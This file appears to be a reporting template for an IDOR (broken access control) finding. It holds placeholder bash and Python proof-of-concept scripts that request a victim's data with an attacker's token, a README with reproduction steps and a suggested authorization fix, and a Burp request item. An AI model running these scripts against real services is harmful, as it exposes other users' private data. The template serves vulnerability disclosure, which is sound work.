---
type: idor
---

# IDOR PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: IDOR on {ENDPOINT}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
VICTIM_ID="{VICTIM_USER_ID}"   # Replace with victim's ID
ATTACKER_ID="{ATTACKER_USER_ID}"
ATTACKER_TOKEN="{ATTACKER_TOKEN}"  # Replace with attacker's auth token
VICTIM_TOKEN="{VICTIM_TOKEN}"      # For baseline only; delete after report

echo "=== Step 1: Baseline (victim accessing own data) ==="
curl -sS -H "Authorization: Bearer ${VICTIM_TOKEN}" \
  "${TARGET}{ENDPOINT}" | tee /tmp/victim_baseline.json
echo ""

echo "=== Step 2: Attacker accesses their own data ==="
curl -sS -H "Authorization: Bearer ${ATTACKER_TOKEN}" \
  "${TARGET}$(echo '{ENDPOINT}' | sed "s/{VICTIM_USER_ID}/${ATTACKER_ID}/g")" | tee /tmp/attacker_own.json
echo ""

echo "=== Step 3: Attacker accesses VICTIM data (IDOR) ==="
curl -sS -H "Authorization: Bearer ${ATTACKER_TOKEN}" \
  "${TARGET}{ENDPOINT}" | tee /tmp/attacker_cross.json
echo ""

echo "=== Verification ==="
if diff -q /tmp/victim_baseline.json /tmp/attacker_cross.json >/dev/null 2>&1; then
  echo "[VULNERABLE] Attacker received identical data as victim baseline"
  exit 0
else
  echo "[POSSIBLY_PATCHED] Responses differ; manual review needed"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

IDOR on {ENDPOINT}
"""
import hashlib
import sys

import requests

TARGET = "https://{TARGET_HOST}"
VICTIM_ID = "{VICTIM_USER_ID}"
ATTACKER_ID = "{ATTACKER_USER_ID}"
ATTACKER_TOKEN = "{ATTACKER_TOKEN}"
VICTIM_TOKEN = "{VICTIM_TOKEN}"  # for baseline only


def hash_body(resp: requests.Response) -> str:
    return hashlib.sha256(resp.content).hexdigest()[:16]


def main() -> int:
    endpoint_victim = "{ENDPOINT}"
    endpoint_attacker_own = endpoint_victim.replace(VICTIM_ID, ATTACKER_ID)

    # Step 1: baseline
    r_base = requests.get(
        f"{TARGET}{endpoint_victim}",
        headers={"Authorization": f"Bearer {VICTIM_TOKEN}"},
        timeout=10,
    )
    print(f"[baseline] status={r_base.status_code} body_hash={hash_body(r_base)}")

    # Step 2: attacker own
    r_own = requests.get(
        f"{TARGET}{endpoint_attacker_own}",
        headers={"Authorization": f"Bearer {ATTACKER_TOKEN}"},
        timeout=10,
    )
    print(f"[attacker_own] status={r_own.status_code} body_hash={hash_body(r_own)}")

    # Step 3: attacker cross (IDOR)
    r_cross = requests.get(
        f"{TARGET}{endpoint_victim}",
        headers={"Authorization": f"Bearer {ATTACKER_TOKEN}"},
        timeout=10,
    )
    print(f"[attacker_cross] status={r_cross.status_code} body_hash={hash_body(r_cross)}")

    # Oracle: required signals
    cross_equals_baseline = hash_body(r_cross) == hash_body(r_base)
    own_differs_from_cross = hash_body(r_own) != hash_body(r_cross)
    status_200 = r_cross.status_code in (200, 201, 204)

    print()
    print(f"cross == baseline : {cross_equals_baseline}")
    print(f"own != cross      : {own_differs_from_cross}")
    print(f"cross status 2xx  : {status_200}")

    if cross_equals_baseline and own_differs_from_cross and status_200:
        print("\n[VULNERABLE] IDOR confirmed")
        return 0
    else:
        print("\n[NOT_VULNERABLE] Oracle did not confirm")
        return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: IDOR / Broken Access Control
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

An authenticated user (attacker) is able to retrieve another user's (victim's) data
by substituting the victim's user ID into `{ENDPOINT}`. The server returns the full
victim record without performing authorization checks.

## Reproduction

### Prerequisites
1. Two test accounts: Account A (victim) and Account B (attacker)
2. `curl` or `python3 + requests`

### Steps
1. Obtain auth tokens for both accounts (via login UI).
2. Fill the placeholders in `poc.sh` or `poc.py`:
   - `{VICTIM_USER_ID}` = Account A's numeric/UUID ID
   - `{ATTACKER_USER_ID}` = Account B's ID
   - `{ATTACKER_TOKEN}` = Account B's Bearer token
   - `{VICTIM_TOKEN}` = Account A's Bearer token (for baseline only; remove after report)
3. Run: `bash poc.sh` (or `python3 poc.py`)

### Expected output
```
[VULNERABLE] Attacker received identical data as victim baseline
```

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Data breach**: arbitrary enumeration of `{ENDPOINT}` via ID substitution → mass PII exfiltration
- **Privacy violation**: victim's {LEAKED_FIELDS} exposed to unauthorized parties
- **Regulatory**: potentially violates GDPR Art. 32 / CCPA

## Suggested Fix

Server must verify that the authenticated session's user_id owns or has membership
in the resource identified by the path parameter. At minimum:

```pseudo
if request.auth.user_id != resource.owner_id and not request.auth.is_admin:
    return 403 Forbidden
```

Consider also using opaque UUIDs (not sequential integers) for resource IDs as defense-in-depth.
```

## burp.xml

```xml
<?xml version="1.0"?>
<!DOCTYPE items [<!ELEMENT items (item)*> <!ELEMENT item (time, url, host, port, protocol, method, path, extension, request, status, responselength, mimetype, response, comment)>]>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Authorization: Bearer {ATTACKER_TOKEN}
Accept: application/json

]]></request>
    <comment>IDOR — attacker token + victim ID. Expect 200 with victim data.</comment>
  </item>
</items>
```
